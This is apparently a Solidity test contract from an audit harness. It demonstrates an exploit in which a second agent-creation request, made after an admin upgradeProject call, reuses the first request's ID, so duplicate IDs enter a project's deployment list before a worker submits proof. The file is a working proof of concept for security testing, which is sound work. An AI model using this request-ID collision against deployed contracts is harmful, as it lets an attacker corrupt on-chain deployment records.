// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L11_r2 is ExhibitHarness {
    address private constant USER = address(0xB0B);
    address private constant WORKER = address(0xCAFE);

    function _setupZeroCostPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        mockToken.mint(USER, 1e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _firstRequest() private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url1",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupZeroCostPayment();

        bytes32 req1 = _firstRequest();

        // reset project request pointers so a second deployment request can be made
        blueprint.upgradeProject(projectId);

        vm.prank(USER);
        bytes32 req2 = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url2",
            address(mockToken)
        );

        assertEq(req2, req1, "requestID did not collide");

        (, , bytes32[] memory ids) = blueprint.getProjectInfo(projectId);
        assertEq(ids.length, 2, "deployment list length");
        assertEq(ids[0], ids[1], "duplicate request id in list");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, req1);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(projectId, req1, "proof");

        assertEq(blueprint.getDeploymentProof(req1), "proof", "proof not stored");
    }
}

